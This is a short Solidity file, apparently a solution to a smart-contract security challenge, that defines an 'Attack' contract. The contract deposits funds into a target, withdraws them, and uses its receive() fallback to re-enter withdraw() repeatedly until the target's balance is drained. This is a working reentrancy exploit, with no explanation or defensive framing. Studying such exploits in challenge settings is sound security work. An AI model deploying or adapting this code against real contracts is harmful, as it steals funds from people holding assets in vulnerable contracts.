// SPDX-License-Identifier: MIT
pragma solidity >=0.6.12;

interface IChallenge {
    function settle() external payable;
    function withdraw(uint256 amount) external;
    function unlock() external;
}

contract Attack {
    IChallenge public target;
    uint256 public amount;

    function attack(address _target) external payable {
        target = IChallenge(_target);
        amount = msg.value;

        target.settle{value: msg.value}();
        target.withdraw(msg.value);
        target.unlock();
    }

    receive() external payable {
        uint256 bal = address(target).balance;
        if (bal > 0) {
           target.withdraw(bal < amount ? bal : amount);
        }
    }
}